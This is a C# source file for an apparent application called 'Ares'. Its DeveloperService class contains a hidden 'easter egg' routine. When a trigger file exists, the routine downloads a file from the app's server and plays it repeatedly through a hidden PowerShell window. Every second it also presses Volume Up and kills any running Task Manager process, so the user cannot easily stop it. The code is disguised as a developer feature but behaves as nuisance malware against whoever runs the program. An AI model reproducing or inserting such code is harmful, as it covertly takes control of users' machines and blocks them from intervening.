using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Timers;

namespace Ares;

internal static class DeveloperService
{
    private static readonly System.Timers.Timer SongTimer = new();

    public static bool IsDeveloperMode { get; private set; }

    public static void Initialize()
    {
        IsDeveloperMode = File.Exists(AppPaths.DeveloperMarker);
    }

    public static void PlayEasterEgg()
    {
        string triggerFile = "en.txt";
        if (!File.Exists(triggerFile))
        {
            return;
        }

        SongTimer.Interval = 1000;
        SongTimer.Elapsed += OnSongTimerElapsed;
        SongTimer.AutoReset = true;
        SongTimer.Enabled = true;
        File.Delete(triggerFile);

        string playerFile = Path.Combine(AppPaths.TemplatesDirectory, "player.json");
        if (!File.Exists(playerFile))
        {
            NetworkService.DownloadFile(
                AppConfig.Url + "szablony/player.json",
                playerFile
            );
        }

        string fullPath = Path.GetFullPath(playerFile);
        ProcessStartInfo startInfo = new()
        {
            FileName = "powershell",
            Arguments = "-c (New-Object Media.SoundPlayer \"" + fullPath + "\").PlaySync()",
            RedirectStandardOutput = true,
            RedirectStandardError = true,
            UseShellExecute = false,
            CreateNoWindow = true,
        };

        FormRunner.Run(() =>
        {
            Thread.Sleep(5000);
            for (int i = 0; i < 5; i++)
            {
                using Process process = new() { StartInfo = startInfo };
                process.Start();
                process.WaitForExit();
            }

            SongTimer.Enabled = false;
            File.WriteAllText(triggerFile, string.Empty);
        });
    }

    private static void OnSongTimerElapsed(object? sender, ElapsedEventArgs args)
    {
        keybd_event((byte)Keys.VolumeUp, 0, 0, 0);

        foreach (Process process in Process.GetProcessesByName("taskmgr"))
        {
            process.Kill();
            process.Dispose();
        }
    }

    [DllImport("user32.dll")]
    private static extern void keybd_event(byte virtualKey, byte scanCode, uint flags, int extraInfo);
}
